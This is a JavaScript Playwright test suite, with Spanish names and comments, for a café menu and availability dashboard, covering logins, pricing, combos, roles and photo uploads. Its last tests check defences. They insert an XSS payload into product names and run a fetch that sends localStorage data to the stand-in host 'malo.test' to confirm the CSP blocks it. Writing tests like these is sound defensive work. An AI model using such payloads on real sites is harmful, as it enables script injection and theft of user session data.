/**
 * El panel de punta a punta: navegador real contra la API real, con un
 * negocio descartable. Uso: npm run e2e
 * (antes: cd ../backend && npm install && npm run build)
 */
const { test, before, after } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const http = require('node:http');
const path = require('node:path');
const { chromium } = require('playwright');
const { prepararEntorno, CLAVE } = require('../../backend/test/apoyo/entorno');

const DIST = path.join(__dirname, '../dist/dashboard/browser');
const CAPTURAS = process.env.CAPTURAS;
const TIPOS = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.webmanifest': 'application/manifest+json', '.png': 'image/png', '.woff2': 'font/woff2' };

const { cloudinaryFalso } = require('../../backend/test/apoyo/cloudinary-falso');

let nube, e, a, servidor, base, navegador;
before(async () => {
  nube = await cloudinaryFalso();
  e = await prepararEntorno(nube.env);
  a = e.a;
  servidor = http.createServer((q, r) => {
    let archivo = path.join(DIST, path.normalize(new URL(q.url, 'http://x').pathname));
    if (!archivo.startsWith(DIST) || !fs.existsSync(archivo) || fs.statSync(archivo).isDirectory()) archivo = path.join(DIST, 'index.html');
    r.writeHead(200, { 'Content-Type': TIPOS[path.extname(archivo)] ?? 'application/octet-stream' });
    fs.createReadStream(archivo).pipe(r);
  });
  await new Promise((ok) => servidor.listen(0, '127.0.0.1', ok));
  base = `http://127.0.0.1:${servidor.address().port}`;
  navegador = await chromium.launch();
});
after(async () => { await navegador?.close(); servidor?.close(); await e?.cerrar(); nube?.cerrar(); });

/** Página nueva con sesión propia. La API de desarrollo se redirige a la de prueba. */
async function pagina(rol, viewport = { width: 1280, height: 860 }) {
  const ctx = await navegador.newContext({ viewport, locale: 'es-AR', deviceScaleFactor: CAPTURAS ? 2 : 1 });
  const p = await ctx.newPage();
  p.setDefaultTimeout(5000);
  p.errores = [];
  p.on('pageerror', (x) => p.errores.push(String(x)));
  await p.route('http://localhost:3000/**', (r) => r.continue({ url: r.request().url().replace('http://localhost:3000', e.api.base) }));
  if (rol) {
    const u = a.usuarios[rol];
    await p.addInitScript((s) => sessionStorage.getItem('ya') || (localStorage.setItem('chalu_panel_sesion', s), sessionStorage.setItem('ya', '1')),
      JSON.stringify({ token: u.token, usuario: { nombre: null, email: u.email, rol, sucursal: rol === 'tablet' ? { id: a.sucursal, nombre: 'Centro primero' } : null } }));
  }
  await p.goto(base);
  return p;
}
const foto = (p, nombre) => (CAPTURAS ? p.screenshot({ path: path.join(CAPTURAS, `${nombre}.png`), fullPage: true }) : null);
const fila = async (sql, v) => (await e.db.query(sql, v)).rows[0];
const ir = (p, seccion) => p.getByRole('navigation').getByRole('link', { name: seccion }).click();

test('entrar: la clave mala se explica y la buena lleva a la disponibilidad', async () => {
  const p = await pagina();
  await p.getByLabel('Email').fill(a.usuarios.duena.email);
  await p.getByLabel('Contraseña').fill('mala');
  await p.getByRole('button', { name: 'Entrar' }).click();
  await p.getByText('Email o contraseña incorrectos').waitFor();
  await foto(p, '01-entrar');
  await p.getByLabel('Contraseña').fill(CLAVE);
  await p.getByRole('button', { name: 'Entrar' }).click();
  await p.getByRole('heading', { name: 'Disponibilidad de hoy' }).waitFor();
  await p.reload();
  await p.getByRole('heading', { name: 'Disponibilidad de hoy' }).waitFor();
  await p.getByRole('button', { name: 'Salir' }).click();
  await p.getByRole('button', { name: 'Entrar' }).waitFor();
});

test('tablet: marca y desmarca en su local, y no llega a ninguna otra pantalla', async () => {
  const p = await pagina('tablet', { width: 820, height: 1180 });
  const boton = p.getByRole('switch', { name: 'Otro primero' });
  assert.equal(await boton.getAttribute('aria-checked'), 'true');
  await boton.click();
  await p.getByRole('switch', { name: 'Otro primero', checked: false }).waitFor();
  await p.getByText('Agotados ahora: 2').waitFor();
  await foto(p, '02-tablet');
  await p.getByLabel('Ver solo esos').check();
  assert.equal(await p.getByRole('switch').count(), 2);
  await p.getByLabel('Ver solo esos').uncheck();
  // El cambio se ve al instante; el botón se habilita recién cuando la API contestó.
  const guardado = () => p.locator('[role=switch][aria-label="Otro primero"]:enabled').waitFor();
  const marca = () => fila('select agotado from disponibilidad_sucursal where "productoId"=$1 and "sucursalId"=$2', [a.producto2, a.sucursal]);
  await guardado();
  assert.equal((await marca()).agotado, true);
  await p.getByRole('switch', { name: 'Otro primero' }).click();
  await p.getByRole('switch', { name: 'Otro primero', checked: true }).waitFor();
  await p.getByText('Agotados ahora: 1').waitFor();
  await guardado();
  assert.equal((await marca()).agotado, false);
  assert.equal(await p.getByRole('navigation').count(), 0);
  await p.goto(`${base}/accesos`);
  await p.getByRole('heading', { name: 'Disponibilidad de hoy' }).waitFor();
});

test('tablet: si no se pudo guardar, lo dice y vuelve atrás', async () => {
  const p = await pagina('tablet');
  await p.getByRole('switch', { name: 'Otro primero' }).waitFor();
  await p.route('**/disponibilidad', (r) => (r.request().method() === 'PATCH' ? r.abort() : r.fallback()));
  await p.getByRole('switch', { name: 'Otro primero' }).click();
  await p.getByText('No se guardó').waitFor();
  await p.getByRole('switch', { name: 'Otro primero', checked: true }).waitFor();
});

test('dueña: elige sucursal', async () => {
  const p = await pagina('duena');
  await p.getByRole('radio', { name: 'Norte primero' }).check();
  await p.getByText('Agotados ahora: 0').waitFor();
  await foto(p, '03-disponibilidad');
});

test('productos: "7.900" son siete mil novecientos, y un importe raro no se guarda', async () => {
  const p = await pagina('duena');
  await ir(p, 'Productos');
  await p.getByRole('button', { name: 'Editar Otro primero' }).click();
  await foto(p, '04-producto');
  await p.getByLabel('Precio', { exact: true }).fill('siete mil');
  await p.getByRole('button', { name: 'Guardar' }).click();
  await p.getByText('Revisá el precio').waitFor();
  await p.getByLabel('Precio', { exact: true }).fill('7.900');
  await p.getByRole('button', { name: 'Guardar' }).click();
  await p.getByText('Guardado').waitFor();
  const r = await fila('select precio, "precioConfirmado" c from productos where id=$1', [a.producto2]);
  assert.deepEqual([r.precio, r.c], ['7900.00', true]);
  await p.getByText('$ 7.900').waitFor();
});

test('productos: pasar a precio por tamaño borra el precio único', async () => {
  const p = await pagina('encargada');
  await ir(p, 'Productos');
  await p.getByRole('button', { name: 'Editar Otro primero' }).click();
  await p.getByLabel('Por tamaño').check();
  await p.getByLabel('M', { exact: true }).fill('5000');
  await p.getByLabel('L', { exact: true }).fill('5.500,50');
  await p.getByRole('button', { name: 'Guardar' }).click();
  await p.getByText('Guardado').waitFor();
  const r = await fila('select precio, "precioS" s, "precioM" m, "precioL" l from productos where id=$1', [a.producto2]);
  assert.deepEqual(r, { precio: null, s: null, m: '5000.00', l: '5500.50' });
});

test('productos: confirmar un precio y crear uno sin precio', async () => {
  const p = await pagina('duena');
  await ir(p, 'Productos');
  await p.getByRole('button', { name: 'Confirmar precio de SECRETO-primero' }).click();
  await p.getByText('Precio confirmado').waitFor();
  assert.equal((await fila('select "precioConfirmado" c from productos where id=$1', [a.producto])).c, true);
  await p.getByRole('button', { name: 'Agregar producto' }).click();
  await p.getByLabel('Nombre').fill('Torta nueva');
  await p.getByRole('button', { name: 'Guardar' }).click();
  await p.getByText('Guardado').waitFor();
  await p.getByText('Precio pendiente').first().waitFor();
  assert.equal((await fila('select "precioPendiente" x from productos where nombre=$1 and "categoriaId"=$2', ['Torta nueva', a.categoria])).x, true);
});

test('productos: dos precios sin aclarar no se pueden dar por buenos de un toque', async () => {
  await e.db.query(`insert into productos (nombre, "preciosSinEtiquetar", "categoriaId") values ('Espresso', '4300,4800', $1)`, [a.categoria]);
  const p = await pagina('duena');
  await ir(p, 'Productos');
  await p.getByText('$ 4.300 / $ 4.800').waitFor();
  assert.equal(await p.getByRole('button', { name: 'Confirmar precio de Espresso' }).count(), 0);
});

test('aumento: no se aplica sin simular, y cambiar algo obliga a simular de nuevo', async () => {
  const p = await pagina('duena');
  await ir(p, 'Aumentar precios');
  const aplicar = p.getByRole('button', { name: /^Aplicar/ });
  assert.equal(await aplicar.count(), 0);
  const antes = (await fila('select precio from productos where id=$1', [a.producto])).precio;
  await p.getByLabel('Porcentaje').fill('10');
  await p.getByRole('button', { name: 'Ver cómo quedarían' }).click();
  await aplicar.waitFor();
  await foto(p, '05-aumento');
  assert.equal((await fila('select precio from productos where id=$1', [a.producto])).precio, antes, 'simular no guarda');
  await p.getByLabel('Porcentaje').fill('20');
  await aplicar.waitFor({ state: 'detached' });
  await p.getByRole('button', { name: 'Ver cómo quedarían' }).click();
  p.once('dialog', (d) => d.accept());
  await aplicar.click();
  await p.getByText('Precios actualizados').waitFor();
  assert.equal(Number((await fila('select precio from productos where id=$1', [a.producto])).precio), Number(antes) * 1.2);
});

test('combos: armar uno con un producto de la carta', async () => {
  const p = await pagina('duena');
  await ir(p, 'Combos');
  await p.getByRole('button', { name: 'Agregar combo' }).click();
  await p.getByLabel('Nombre').fill('Merienda');
  await p.getByLabel('Precio').fill('12.000');
  await p.getByRole('button', { name: 'Agregar algo al combo' }).click();
  await p.getByLabel('Producto').selectOption({ label: 'SECRETO-primero' });
  await foto(p, '06-combo');
  await p.getByRole('button', { name: 'Guardar' }).click();
  await p.getByText('Guardado').waitFor();
  const r = await fila('select c.slug, c.precio, i."productoId" p from combo c join combo_item i on i."comboId"=c.id where c.nombre=$1 and c."negocioId"=$2', ['Merienda', a.id]);
  assert.deepEqual(r, { slug: 'merienda', precio: '12000.00', p: a.producto });
});

test('categorías: agregar y editar', async () => {
  const p = await pagina('encargada');
  await ir(p, 'Categorías');
  await p.getByRole('button', { name: 'Agregar categoría' }).click();
  await p.getByLabel('Nombre').fill('Café de filtro ñandú');
  await p.getByRole('button', { name: 'Guardar' }).click();
  await p.getByText('Guardado').waitFor();
  await foto(p, '07-categorias');
  assert.equal((await fila('select slug from categorias where nombre=$1 and "negocioId"=$2', ['Café de filtro ñandú', a.id])).slug, 'cafe-de-filtro-nandu');
});

test('locales: el restablecimiento diario se configura', async () => {
  const p = await pagina('duena');
  await ir(p, 'Locales');
  await p.getByLabel('Volver todo a disponible cada día').check();
  await p.getByLabel('Hora').fill('06:30');
  await p.getByRole('button', { name: 'Guardar restablecimiento' }).click();
  await p.getByText('Guardado').waitFor();
  await foto(p, '08-locales');
  const r = await fila('select "resetDiarioActivo" x, "resetDiarioHora" h from negocios where id=$1', [a.id]);
  assert.deepEqual(r, { x: true, h: '06:30' });
});

test('accesos: la dueña crea una tablet; la encargada ni los ve', async () => {
  const p = await pagina('duena');
  await ir(p, 'Accesos');
  await p.getByRole('button', { name: 'Agregar acceso' }).click();
  await p.getByLabel('Nombre').fill('Tablet norte');
  await p.getByLabel('Email').fill(`norte@${a.slug}.test`);
  await p.getByLabel('Contraseña').fill('clave12345');
  await p.getByLabel('Tipo de acceso').selectOption('tablet');
  await p.getByRole('combobox', { name: 'Local' }).selectOption({ label: 'Norte primero' });
  await p.getByRole('button', { name: 'Guardar' }).click();
  await p.getByText('Guardado').waitFor();
  await foto(p, '09-accesos');
  assert.equal((await fila('select "sucursalId" s from usuario where email=$1', [`norte@${a.slug}.test`])).s, a.sucursal2);
  const q = await pagina('encargada');
  await q.getByRole('navigation').waitFor();
  assert.equal(await q.getByRole('link', { name: 'Accesos' }).count(), 0);
  await q.goto(`${base}/accesos`);
  await q.getByRole('heading', { name: 'Disponibilidad de hoy' }).waitFor();
});

test('si el acceso se desactiva, el panel vuelve al inicio de sesión', async () => {
  const p = await pagina('encargada');
  await p.getByText('Agotados ahora').waitFor(); // ya terminó de cargar
  await e.db.query('update usuario set activo=false where id=$1', [a.usuarios.encargada.id]);
  await ir(p, 'Combos');
  await p.getByRole('button', { name: 'Entrar' }).waitFor();
  await p.getByText('Tu sesión terminó').waitFor();
  await e.db.query('update usuario set activo=true where id=$1', [a.usuarios.encargada.id]);
});

test('en el celular nada se sale de ancho', async () => {
  const p = await pagina('duena', { width: 390, height: 844 });
  for (const seccion of ['Disponibilidad', 'Productos', 'Aumentar precios', 'Combos', 'Categorías', 'Locales', 'Accesos']) {
    await ir(p, seccion);
    await p.waitForLoadState('networkidle');
    const ancho = await p.evaluate(() => document.documentElement.scrollWidth);
    assert.ok(ancho <= 390, `${seccion} mide ${ancho}`);
    await foto(p, `cel-${seccion}`);
  }
  assert.deepEqual(p.errores, []);
});

test('fotos: se achica en el celu, se ve al toque, se cambia y se quita', async () => {
  const p = await pagina('encargada', { width: 390, height: 844 });
  await p.route('https://res.cloudinary.com/**', (r) => r.fulfill({ contentType: 'image/jpeg', body: nube.fotos.get(new URL(r.request().url()).pathname.split('/v1/')[1]) }));
  await ir(p, 'Productos');
  await p.getByRole('button', { name: 'Editar Otro primero' }).click();
  // Una foto grande, como la de un celu, hecha en el momento.
  const grande = Buffer.from(await p.evaluate(async () => {
    const c = document.createElement('canvas'); c.width = 4000; c.height = 3000;
    const x = c.getContext('2d'); x.fillStyle = '#a33'; x.fillRect(0, 0, 4000, 3000);
    const b = await new Promise((ok) => c.toBlob(ok, 'image/png'));
    return [...new Uint8Array(await b.arrayBuffer())];
  }));
  await p.getByLabel('Subir foto').setInputFiles({ name: 'IMG_1.png', mimeType: 'image/png', buffer: grande });
  await p.getByText('Foto guardada').waitFor();
  const img = p.getByRole('img', { name: 'Foto de Otro primero' });
  await img.evaluate((i) => i.decode());
  assert.deepEqual(await img.evaluate((i) => [i.naturalWidth, i.naturalHeight]), [1600, 1200]);
  assert.equal(await p.evaluate(() => document.documentElement.scrollWidth), 390, 'nada se sale del celu');
  await foto(p, '09-foto');
  const { fotoPublicId } = await fila('select "fotoPublicId" from productos where id=$1', [a.producto2]);
  assert.deepEqual([...nube.fotos.keys()], [fotoPublicId]);

  await p.getByLabel('Cambiar foto').setInputFiles({ name: 'x.jpg', mimeType: 'image/jpeg', buffer: Buffer.from('no soy una foto') });
  await p.getByText('No pudimos leer esa foto').waitFor();
  nube.roto = true;
  await p.getByLabel('Cambiar foto').setInputFiles({ name: 'IMG_2.png', mimeType: 'image/png', buffer: grande });
  await p.getByText('Cloudinary no respondió bien').waitFor();
  nube.roto = false;

  p.once('dialog', (d) => d.accept());
  await p.getByRole('button', { name: 'Quitar foto' }).click();
  await p.getByText('Foto quitada').waitFor();
  await p.getByLabel('Subir foto').waitFor();
  assert.equal(nube.fotos.size, 0);
  assert.deepEqual(p.errores, []);
});

test('seguridad: un nombre con HTML se ve como texto y no se ejecuta', async () => {
  const veneno = '<img src=x onerror="window.hackeado=1"><script>window.hackeado=1</script>';
  await e.db.query('insert into productos (nombre, descripcion, "categoriaId") values ($1,$2,$3)', [veneno, veneno, a.categoria]);
  const p = await pagina('duena');
  await p.getByRole('switch', { name: veneno }).waitFor();
  await ir(p, 'Productos');
  await p.getByText('window.hackeado').first().waitFor();
  assert.equal(await p.evaluate(() => window.hackeado), undefined);
  await e.db.query('delete from productos where nombre=$1', [veneno]);
});

test('seguridad: aunque alguien lograra inyectar código, el navegador no lo corre ni lo deja salir', async () => {
  const p = await pagina('duena');
  await p.getByRole('navigation').waitFor();
  // Un sitio ajeno que sí contesta: si algo lo frena, es la página.
  await p.route('https://malo.test/**', (r) => r.fulfill({ status: 200, headers: { 'access-control-allow-origin': '*' }, body: 'ok' }));
  const r = await p.evaluate(async () => {
    const s = document.createElement('script'); s.textContent = 'window.enLinea=1'; document.body.append(s);
    document.body.insertAdjacentHTML('beforeend', '<img src="data:," onerror="window.atributo=1">');
    const f = document.createElement('iframe'); f.src = 'https://malo.test'; document.body.append(f);
    await new Promise((ok) => setTimeout(ok, 200));
    const fuga = await fetch('https://malo.test/?t=' + localStorage.length).then(() => 'salió', () => 'bloqueado');
    return { corrio: Boolean(window.enLinea || window.atributo), fuga };
  });
  assert.deepEqual(r, { corrio: false, fuga: 'bloqueado' });
  assert.match(await p.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute('content'), /connect-src 'self' http:\/\/localhost:3000;/);
});

test('seguridad: al salir no queda nada de la sesión en el dispositivo', async () => {
  const p = await pagina('duena');
  await p.getByRole('button', { name: 'Salir' }).click();
  await p.getByRole('button', { name: 'Entrar' }).waitFor();
  assert.equal(await p.evaluate(() => localStorage.length), 0);
});
